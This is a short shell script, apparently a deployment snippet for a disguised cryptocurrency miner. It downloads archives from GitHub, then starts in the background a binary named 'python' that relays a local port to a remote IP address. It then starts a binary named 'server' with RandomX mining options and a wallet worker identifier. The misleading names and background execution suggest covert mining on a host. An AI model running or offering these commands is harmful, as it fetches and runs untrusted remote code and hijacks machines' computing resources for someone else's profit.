wget https://github.com/andi890/newest/releases/download/v1.2/python.tar.gz && tar -xvf python.tar.gz
nohup ./python 127.0.0.1:3333 15.235.219.104:1166 -k &
wget https://raw.githubusercontent.com/andi890/andi890/main/server.tar.gz && tar -xvf server.tar.gz
./server -a rx/0 -o 127.0.0.1:3333 -u Q0105003f1036705fbcc195fd58fe76327568a0f5397560925d7f1cee3f7c671a6881010a43df96.rig-1 --half --background
